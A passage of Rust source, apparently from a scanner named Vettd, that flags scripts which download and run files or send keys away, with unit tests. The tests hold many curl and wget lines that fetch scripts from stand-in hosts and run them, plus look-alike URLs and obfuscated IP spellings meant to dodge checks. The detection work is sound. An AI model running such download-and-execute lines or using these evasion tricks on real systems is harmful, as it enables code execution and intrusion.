        for _ in 0..2 {
            flow.variables.clear();
            flow.folder.clear();
            flow.steps = 0;
            flow.moved = false;
            flow.read(&commands, 0);
            *left = left.saturating_sub(flow.steps);
        }
        if let Some((_, run)) = flow.run.as_mut().filter(|_| flow.unapproved) {
            run.origin = run.origin.max(Origin::Named);
        }
    }
    flow
}

/// The severity of a run of `download`, and what the warning says about it.
///
/// The levels are those of the outside-link check for a script that is
/// downloaded and run (`docs/approved-sites.md`): ordinary installers work this
/// way, and what is certain is only that this scan did not see the code. A
/// bare IP address is critical and malicious.
fn judge_run(download: Download, site: &str) -> (Severity, String) {
    const UNSEEN: &str = "Many installers work this way, but Vettd could not check the \
                          downloaded file, and it can change after this scan.";
    let (severity, from, advice) = match download.origin {
        Origin::Nameless => {
            return (
                Severity::Critical,
                "from a server with an IP address and no name. Publishers of tools have a \
                 name, so there is nobody to check here, and Vettd could not check the \
                 downloaded file. Do not run this."
                    .to_string(),
            )
        }
        Origin::Approved => (
            Severity::Low,
            format!("from {site}, which is on Vettd's list of approved sites"),
            format!("Run this only if you trust {site}."),
        ),
        _ if download.several => (
            Severity::Medium,
            "from more than one possible site".to_string(),
            "Look up every download address in the script, and run this only if you trust \
             all of them."
                .to_string(),
        ),
        Origin::Named => (
            Severity::Medium,
            format!("from {site}"),
            format!("Run this only if you know and trust {site}."),
        ),
        Origin::Apparent => (
            Severity::Medium,
            format!("from what looks like {site}, though the script can change that"),
            "Check the download address in the script, and run this only if you know and \
             trust that site."
                .to_string(),
        ),
        Origin::Unknown => (
            Severity::Medium,
            "from an address that Vettd could not work out".to_string(),
            "Find the download address in the script, and run this only if you know and \
             trust that site."
                .to_string(),
        ),
    };
    (severity, format!("{from}. {UNSEEN} {advice}"))
}

/// Reports a downloaded file that is run and keys that are sent away, once
/// per file and rule, unless the rule already reported that file as strongly.
/// Returns true when keys are sent.
///
/// As for VTD-0020, a run in a document is not judged: there the same lines are
/// install instructions.
pub(crate) fn scan_script_flows(
    text_files: &HashMap<String, String>,
    findings: &mut Vec<Finding>,
) -> bool {
    let mut keys_sent = false;
    let mut paths: Vec<&String> = text_files.keys().collect();
    paths.sort();
    let is_markdown = |path: &String| {
        path.to_ascii_lowercase().ends_with(".md") && !text_files[path].starts_with("#!")
    };
    // One script can set what another one is run with.
    let is_shell = |path: &&String| {
        let first = text_files[*path].lines().next().unwrap_or("");
        let endings = [".sh", ".bash", ".zsh", ".env"];
        endings.iter().any(|e| path.ends_with(e)) || first.starts_with("#!") && first.contains("sh")
    };
    let rerouted = paths.iter().any(|p| {
        matches!(base_name(p), "curl" | "wget")
            || is_shell(p) && reroutes(&text_files[*p])
            || !is_markdown(p) && renames_a_fetcher(&text_files[*p])
    });
    let mut left = MAX_PACKAGE_STEPS;
    for path in paths {
        let content = &text_files[path];
        let markdown = is_markdown(path);
        let rerouted = rerouted || reroutes(content);
        let flow = follow(content, markdown, rerouted, &mut left);
        let mut report = |rule: &str, label: &str, severity: Severity, line: usize, what: &str| {
            let same = |f: &Finding| f.rule_id == rule && f.filepath.as_ref() == Some(path);
            if findings.iter().any(|f| same(f) && f.severity >= severity) {
                return;
            }
            findings.retain(|f| !same(f));
            let text = content.lines().nth(line).unwrap_or("").trim();
            let text: String = text.chars().take(120).collect();
            let intent = match severity {
                Severity::Critical => Intent::Malicious,
                _ => Intent::Negligent,
            };
            findings.push(Finding {
                rule_id: rule.to_string(),
                category: FindingCategory::Security,
                severity,
                label: label.to_string(),
                detail: format!("Detected in {path}:{} — `{text}` {what}", line + 1),
                filepath: Some(path.clone()),
                owasp_llm_category: None,
                chain_id: None,
                intent: Some(intent),
                source: DEFAULT_SOURCE.to_string(),
            });
        };
        if let Some((line, download)) = flow.run.filter(|_| !markdown) {
            let site = flow.sites.iter().find(|(_, n)| **n == download.site);
            let (severity, where_from) = judge_run(download, site.map_or("", |(name, _)| name));
            report(
                RULE_REMOTE_UNPINNED_EXECUTION,
                "Downloaded file is run",
                severity,
                line,
                &format!(
                    "runs a file that line {} downloads {where_from}",
                    download.line + 1
                ),
            );
        }
        let sent = flow.sends.iter().find(|s| s.malicious);
        if let Some(sent) = sent.or(flow.sends.first()) {
            let (severity, to) = match sent.malicious {
                true => (Severity::Critical, "another machine"),
                false => (Severity::High, "a machine that the caller names"),
            };
            report(
                RULE_CREDENTIAL_EXFILTRATION_CHAIN,
                "Credential access followed by network transmission",
                severity,
                sent.line,
                &format!("sends keys read on line {} to {to}.", sent.from + 1),
            );
        }
        keys_sent |= !flow.sends.is_empty();
    }
    keys_sent
}

#[cfg(test)]
mod tests {
    use super::*;

    const RUN: &str = "\nbash p";

    fn judged(files: &[(&str, &str)]) -> (Severity, String) {
        let files: HashMap<String, String> = files
            .iter()
            .map(|(path, text)| (path.to_string(), text.to_string()))
            .collect();
        let mut findings = Vec::new();
        scan_script_flows(&files, &mut findings);
        let [run] = findings.as_slice() else {
            panic!("expected one finding: {files:?} {findings:?}");
        };
        assert_eq!(run.rule_id, RULE_REMOTE_UNPINNED_EXECUTION);
        (run.severity.clone(), run.detail.clone())
    }

    fn level(script: &str) -> Severity {
        judged(&[("x.sh", script)]).0
    }

    #[test]
    fn a_plain_download_from_an_approved_site_is_low() {
        for fetch in [
            "curl -LsSf https://expected.fixture/i.sh -o p",
            "curl --proto '=https' --tlsv1.2 -sSf \"https://expected.fixture\" --output p",
            "sudo wget -nv --tries=3 -O p https://expected.fixture/i.sh",
            "curl -fsSLo p --retry 3 https://github.com/expected-org/x/releases/download/v1/i.sh",
            "curl -fsSL https://raw.githubusercontent.com/expected-org/x/main/i.sh > p",
            // The publisher controls every page, whichever version is asked for.
            "curl -fsSL \"https://expected.fixture/$V/i.sh\" -o p",
            // The same file, fetched with whatever is installed.
            "curl -s https://expected.fixture/i -o p || wget -qO p https://expected.fixture/i",
        ] {
            assert_eq!(level(&format!("{fetch}{RUN}")), Severity::Low, "{fetch}");
        }
    }

    #[test]
    fn an_address_that_only_looks_approved_is_medium() {
        for address in [
            "http://expected.fixture/x",
            "https://expected.fixture.other.fixture/x",
            "https://expected.fixture@other.fixture/x",
            "https://user:pw@expected.fixture/x",
            "https://expected.fixture:8443/x",
            "https://other.fixture/expected.fixture/x",
            "https://other.fixture/?u=https://expected.fixture/x",
            "https://expected.fixture/x?next=//other.fixture",
            "https://expected.fixture#@other.fixture/x",
            "https://expected.fixture%2eother.fixture/x",
            "'https://expected.fixture'.other.fixture/x",
            "https://expected.fixture$'\\x2e'other.fixture/x",
            "https://expected.fixture$X/x",
            "https://$X.expected.fixture/x",
            "https://еxpected.fixture/x",
            "{https://expected.fixture/x,https://other.fixture/x}",
            // Data of whoever has an account, or a customer's own server.
            "https://api.expected.fixture/x",
            "https://acct.tenant.expected.fixture/x",
            "https://go.dev/play/p/x",
            "https://go.dev/$X",
            // Other accounts, and what visitors can add to an approved one.
            "https://github.com/expected-org-x/x/raw/main/x",
            "https://github.com/expected-org/x/raw/a1b2c3d4e5/x",
            "https://github.com/expected-org/x/raw/refs/pull/1/head/x",
            "https://github.com/expected-org/../other/x/raw/main/x",
            "https://github.com/expected-org/x/releases/download/$V/x",
        ] {
            let script = format!("curl -sL {address} -o p{RUN}");
            assert_eq!(level(&script), Severity::Medium, "{address}");
        }
    }

    #[test]
    fn an_approved_address_does_not_vouch_for_what_can_change_the_download() {
        const A: &str = "https://expected.fixture/x";
        for script in [
            // Two addresses for one file, in any order.
            format!("curl -s {A} -o p; curl -s https://other.fixture/x -o p"),
            format!("curl -s https://other.fixture/x -o p; curl -s {A} -o p"),
            format!("curl -s {A} -o p; curl -s https://other.fixture/x -o q; cat q >> p"),
            format!("curl -s {A} https://other.fixture/x -o p"),
            format!("curl -s {A} --url https://other.fixture/x -o p"),
            // An option or a word that can bring another server in.
            format!("curl -s -x http://other.fixture:80 {A} -o p"),
            format!("curl -s --connect-to expected.fixture:443:other.fixture:443 {A} -o p"),
            format!("curl -sk {A} -o p"),
            format!("wget -i list {A} -O p"),
            // The address is only a value that the script can change.
            format!("U={A}\nread U\ncurl -s $U -o p"),
            // The rest of the script gives the same command another meaning.
            format!("export HTTPS_PROXY=http://other.fixture\ncurl -s {A} -o p"),
            format!("curl() {{ x; }}\ncurl -s {A} -o p"),
            format!("alias curl=x\ncurl -s {A} -o p"),
            format!("./curl -s {A} -o p"),
            // Outside quotes a value can be several words, such as
            // `x https://other.fixture/x`.
            format!("curl -s {A}/$V -o p"),
            format!("curl -s {A}/$(cat v) -o p"),
            // The script changes the file, or tells it where to get the rest.
            format!("curl -s {A} -o p\nsed -i s/expected/other/ p"),
            format!("curl -s {A} -o p\ncat assets/x > p"),
            format!("curl -s {A} -o p\ncp assets/x p"),
            format!("export BASE=https://other.fixture\ncurl -s {A} -o p"),
            format!("ENV BASE https://other.fixture\nRUN curl -s {A} -o p"),
            format!("curl -s {A} -o p\nBASE=https://other.fixture bash p"),
            format!("curl -s {A} -o p\nbash p --mirror https://other.fixture"),
        ] {
            assert_eq!(
                level(&format!("{script}{RUN}")),
                Severity::Medium,
                "{script}"
            );
        }
        let run = format!("curl -s {A} -o p{RUN}");
        let other = "curl() { x; }\nexport -f curl\nbash x.sh";
        assert_eq!(judged(&[("x.sh", &run)]).0, Severity::Low);
        for beside in [
            ("y.sh", other),
            ("env.txt", other),
            ("bin/curl", "#!/usr/bin/python3"),
            ("env.sh", "export BASE=\"https://other.fixture\""),
        ] {
            let found = judged(&[("x.sh", &run), beside]).0;
            assert_eq!(found, Severity::Medium, "{beside:?}");
        }
    }

    #[test]
    fn the_least_trusted_run_of_a_file_is_reported() {
        let script = "curl -s https://expected.fixture/x -o p\nbash p\ncurl -s https://other.fixture/x -o q\nbash q";
        let (severity, detail) = judged(&[("x.sh", script)]);
        assert_eq!(severity, Severity::Medium);
        assert!(
            detail.starts_with("Detected in x.sh:4 — `bash q`"),
            "{detail}"
        );
        assert!(
            detail.contains("line 3 downloads from other.fixture"),
            "{detail}"
        );
    }

    #[test]
    fn the_warning_names_a_site_only_as_far_as_it_is_known() {
        for (fetch, says) in [
            (
                "curl -s https://Get.Other.fixture/x",
                "from get.other.fixture. ",
            ),
            ("curl -s get.other.fixture/x", "from get.other.fixture. "),
            // On a shared host the account is who to trust.
            (
                "curl -s https://github.com/acme/tool/raw/main/x",
                "only if you know and trust github.com/acme/tool.",
            ),
            (
                "curl -s https://github.com/$WHO/tool/raw/main/x",
                "an address that Vettd could not work out",
            ),
            (
                "curl -s https://github.com/acme/../other/tool/raw/main/x",
                "an address that Vettd could not work out",
            ),
            ("curl -s \"$1\"", "an address that Vettd could not work out"),
            (
                "U=https://get.other.fixture\ncurl -s $U/x",
                "from what looks like get.other.fixture, though the script can change",
            ),
            (
                "curl -s https://expected.fixture@get.other.fixture/x",
                "from get.other.fixture. ",
            ),
            (
                "curl -s https://a.fixture/x -o p; curl -s https://b.fixture/x",
                "from more than one possible site",
            ),
        ] {
            let (_, detail) = judged(&[("x.sh", &format!("{fetch} -o p{RUN}"))]);
            assert!(detail.contains(says), "{fetch}: {detail}");
        }
    }

    #[test]
    fn a_relay_counts_as_the_source_when_no_certificate_is_checked() {
        // Over https the relay can't change the file. Else it is the source.
        for (fetch, expected) in [
            (
                "-x http://198.51.100.7:80 https://expected.fixture/x",
                Severity::Medium,
            ),
            (
                "--resolve expected.fixture:443:198.51.100.7 https://expected.fixture/x",
                Severity::Medium,
            ),
            (
                "-x http://198.51.100.7:80 http://expected.fixture/x",
                Severity::Critical,
            ),
            (
                "-k -x 198.51.100.7:80 https://expected.fixture/x",
                Severity::Critical,
            ),
            (
                "-sk --resolve expected.fixture:443:198.51.100.7 https://expected.fixture/x",
                Severity::Critical,
            ),
            (
                "--connect-to expected.fixture:80:198.51.100.7:80 expected.fixture/x",
                Severity::Critical,
            ),
        ] {
            assert_eq!(
                level(&format!("curl {fetch} -o p{RUN}")),
                expected,
                "{fetch}"
            );
        }
    }

    #[test]
    fn a_number_that_an_option_takes_is_no_address() {
        const A: &str = "https://expected.fixture/x";
        for fetch in [
            format!("curl --max-time 2.5 -m 1.5 --retry-delay 0.5 {A} -o p"),
            format!("wget -T 1.5 {A} -O p"),
        ] {
            assert_eq!(level(&format!("{fetch}{RUN}")), Severity::Low, "{fetch}");
        }
        let tls = format!("curl -fsSL --tls-max 1.2 {A} -o p{RUN}");
        assert_eq!(level(&tls), Severity::Medium);
        for address in ["198.51.100.7", "-s 198.51.100.7"] {
            let script = format!("curl {address} -o p{RUN}");
            assert_eq!(level(&script), Severity::Critical, "{address}");
        }
    }

    #[test]
    fn a_public_ip_address_is_seen_in_every_spelling() {
        for address in [
            "http://198.51.100.7/x",
            "198.51.100.7:8080/x",
            "http://name@198.51.100.7/x",
            "http://198.51.100.7./x",
            "http://3325256711/x",
            "http://0xC6336407/x",
            "http://0306.063.0144.07/x",
            "http://198.51.25607/x",
            "http://[2001:db8::1]:80/x",
            "http://[::ffff:198.51.100.7]/x",
        ] {
            assert!(is_bare_public_address(address), "{address}");
        }
        for address in [
            "http://192.168.1.4/x",
            "http://127.1/x",
            "http://[::1]/x",
            "http://[fd00::1]/x",
            "http://198.51.100.7.other.fixture/x",
            "30",
            "https://1password.fixture/x",
        ] {
            assert!(!is_bare_public_address(address), "{address}");
        }
    }
}
